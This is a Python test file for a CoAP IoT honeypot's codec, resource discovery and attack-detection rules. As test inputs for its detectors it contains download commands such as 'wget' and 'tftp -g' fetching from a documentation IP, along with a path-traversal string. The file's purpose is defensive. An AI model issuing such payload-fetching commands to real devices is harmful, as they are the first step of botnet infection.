import pytest
from pydantic import ValidationError

from honeypot.deception.iot.coap.codec import (
    ACCEPT,
    BLOCK2,
    CONTENT,
    GET,
    OBSERVE,
    PROXY_URI,
    URI_PATH,
    Block,
    BlockError,
    CoAPError,
    Message,
    Type,
    code_name,
    decode,
    is_request,
    option_text,
    uint,
)
from honeypot.deception.iot.coap.plugin import link, link_matches, path_text
from honeypot.deception.iot.coap.rules import (
    device_family,
    discovery,
    firmware_path,
    request_findings,
)
from honeypot.deception.iot.coap.settings import DEFAULT_RESOURCES, CoAPSettings, Resource
from honeypot.deception.iot.common import downloads_file


def test_encodes_the_example_of_the_specification() -> None:
    # RFC 7252, appendix A, figure 16: GET /temperature and its answer.
    request = Message(Type.CON, GET, 0x7D34, options=[(URI_PATH, b"temperature")])
    assert request.encode() == b"\x40\x01\x7d\x34\xbbtemperature"
    response = Message(Type.ACK, CONTENT, 0x7D34, payload=b"22.3 C")
    assert response.encode() == b"\x60\x45\x7d\x34\xff22.3 C"


@pytest.mark.parametrize("length", [0, 1, 12, 13, 14, 268, 269, 270, 1000])
def test_messages_survive_a_round_trip(length: int) -> None:
    message = Message(
        Type.NON,
        GET,
        7,
        token=b"\x01\x02\x03",
        options=[(URI_PATH, b"a" * length), (ACCEPT, b""), (258, b"\x1a"), (2049, b"x")],
        payload=b"\xff\x00",
    )
    assert decode(message.encode()) == message


def test_options_are_encoded_in_order_and_keep_repeats() -> None:
    message = Message(Type.CON, GET, 1, options=[(23, b"\x01"), (URI_PATH, b"b"), (URI_PATH, b"a")])
    decoded = decode(message.encode())
    assert decoded.options == [(URI_PATH, b"b"), (URI_PATH, b"a"), (23, b"\x01")]
    assert decoded.values(URI_PATH) == [b"b", b"a"]
    assert decoded.first(ACCEPT) is None


@pytest.mark.parametrize(
    "data",
    [
        b"",
        b"\x40\x01\x00",
        b"\x00\x01\x00\x01",  # version 0
        b"\x80\x01\x00\x01",  # version 2
        b"\x49\x01\x00\x01" + b"t" * 9,  # reserved token length
        b"\x44\x01\x00\x01ab",  # token cut short
        b"\x40\x00\x00\x01\xff",  # empty message with content
        b"\x40\x01\x00\x01\xff",  # marker without payload
        b"\x40\x01\x00\x01\xb5abc",  # option cut short
        b"\x40\x01\x00\x01\xf0",  # reserved delta
        b"\x40\x01\x00\x01\x0f",  # reserved length
        b"\x40\x01\x00\x01\xd0",  # extended delta missing
        b"\x40\x01\x00\x01\xe0\xff\xff",  # option number out of range
    ],
)
def test_malformed_messages_are_refused(data: bytes) -> None:
    with pytest.raises(CoAPError):
        decode(data)


@pytest.mark.parametrize(
    ("block", "value"),
    [
        (Block(0, False, 0), b""),
        (Block(0, True, 6), b"\x0e"),
        (Block(1, False, 2), b"\x12"),
        (Block(16, True, 1), b"\x01\x09"),
        (Block(0xFFFFF, True, 6), b"\xff\xff\xfe"),
    ],
)
def test_block_options(block: Block, value: bytes) -> None:
    assert block.encode() == value
    assert Block.decode(value) == block


def test_block_sizes() -> None:
    assert [Block(0, False, exponent).size for exponent in range(7)] == [
        16,
        32,
        64,
        128,
        256,
        512,
        1024,
    ]
    assert Block(3, False, 2).offset == 192


@pytest.mark.parametrize("value", [b"\x07", b"\x0f", b"\x00\x00\x00\x01"])
def test_bad_block_options_are_refused(value: bytes) -> None:
    with pytest.raises(BlockError):
        Block.decode(value)


def test_codes_and_integers() -> None:
    assert code_name(CONTENT) == "2.05"
    assert code_name(0xA5) == "5.05"
    assert is_request(GET)
    assert not is_request(0)
    assert not is_request(CONTENT)
    assert uint(0) == b""
    assert uint(256) == b"\x01\x00"


@pytest.mark.parametrize(
    ("number", "value", "text"),
    [
        (PROXY_URI, b"http://203.0.113.9/", "http://203.0.113.9/"),
        (URI_PATH, b"\xff", "\ufffd"),
        (OBSERVE, b"", "0"),
        (ACCEPT, b"\x32", "50"),
        (BLOCK2, b"\x1e", "1/1/1024"),
        (BLOCK2, b"\x07", "07"),
        (9, b"\x01\xff", "01ff"),
    ],
)
def test_option_text(number: int, value: bytes, text: str) -> None:
    assert option_text(number, value) == text


def test_a_slash_inside_a_segment_is_escaped() -> None:
    assert path_text(["a", "b/c", "100%"]) == "a/b%2Fc/100%25"


LIGHT = Resource(
    path="actuators/light",
    payload="on",
    resource_type="light",
    interface="actuator",
    writable=True,
)


def test_links() -> None:
    assert link(LIGHT) == '</actuators/light>;rt="light";if="actuator";ct=0'
    assert link(Resource(path="a", payload="{}", content_format=50)) == "</a>;ct=50"


@pytest.mark.parametrize(
    ("query", "matches"),
    [
        ([], True),
        (["rt=light"], True),
        (["rt=li*"], True),
        (["rt=lock"], False),
        (["rt=lo*"], False),
        (["href=/actuators/*"], True),
        (["if=sensor"], False),
        (["rt=light", "if=actuator"], True),
        (["unknown=1"], True),
        (["rt"], True),
    ],
)
def test_link_filters(query: list[str], matches: bool) -> None:
    assert link_matches(LIGHT, query) is matches


def test_a_filter_does_not_match_a_missing_attribute() -> None:
    assert not link_matches(Resource(path="a", payload=""), ["rt=*"])


@pytest.mark.parametrize(
    ("path", "family"),
    [
        ("3/0/4", "LwM2M"),
        ("3/0/5", "LwM2M"),
        ("3/0/9", None),
        ("15001/65537", "IKEA TRADFRI"),
        ("15004/131073", "IKEA TRADFRI"),
        ("oic/sec/doxm", "OCF"),
        ("actuators/light", None),
    ],
)
def test_device_families(path: str, family: str | None) -> None:
    assert device_family(path) == family


@pytest.mark.parametrize(
    ("path", "expected"),
    [
        ("firmware", True),
        ("device/fw", True),
        ("OTA/start", True),
        ("5/0/1", True),
        ("5/0", True),
        ("5/0/3", False),
        ("firmwares", False),
        ("photo", False),
    ],
)
def test_firmware_paths(path: str, expected: bool) -> None:
    assert firmware_path(path) is expected


def rule_ids(method: str, path: str, text: str = "", *, writable: bool = False) -> list[str]:
    findings = request_findings(method, path, path.split("/"), text, writable=writable)
    return [finding.rule_id for finding in findings]


def test_findings() -> None:
    assert rule_ids("GET", "actuators/light", writable=True) == []
    assert rule_ids("PUT", "actuators/light", "off", writable=True) == ["coap-device-control"]
    assert rule_ids("PUT", "unknown", "off") == []
    assert rule_ids("POST", "3/0/4") == ["coap-device-control"]
    assert rule_ids("PUT", "firmware", "x", writable=True) == ["coap-firmware-update"]
    assert rule_ids("POST", "x", "wget http://203.0.113.9/a") == ["coap-download-command"]
    assert rule_ids("GET", "a/../b") == ["coap-path-traversal"]
    assert rule_ids("GET", "a..b") == []


def test_discovery() -> None:
    for path in (".well-known/core", "oic/res", "cit/d"):
        found = discovery("GET", path)
        assert found is not None
        assert found.rule_id == "coap-resource-discovery"
    assert discovery("PUT", "oic/res") is None
    assert discovery("GET", "sensors") is None


def test_downloads_need_a_tool_and_a_source() -> None:
    assert downloads_file("cd /tmp; tftp -g 203.0.113.9")
    assert not downloads_file("curl")
    assert not downloads_file("http://203.0.113.9/")


def test_default_settings() -> None:
    settings = CoAPSettings()
    assert settings.resources == DEFAULT_RESOURCES
    assert any(resource.writable for resource in settings.resources)


@pytest.mark.parametrize(
    "path", ["", "/a", "a/", "a//b", "a b", "../a", "a/.", ".well-known/core", "a?b"]
)
def test_bad_resource_paths_are_refused(path: str) -> None:
    with pytest.raises(ValidationError):
        Resource(path=path, payload="")


def test_attributes_cannot_break_the_link_format() -> None:
    with pytest.raises(ValidationError):
        Resource(path="a", payload="", resource_type='x",')


def test_repeated_paths_are_refused() -> None:
    with pytest.raises(ValidationError, match="same path"):
        CoAPSettings(resources=(LIGHT, LIGHT))
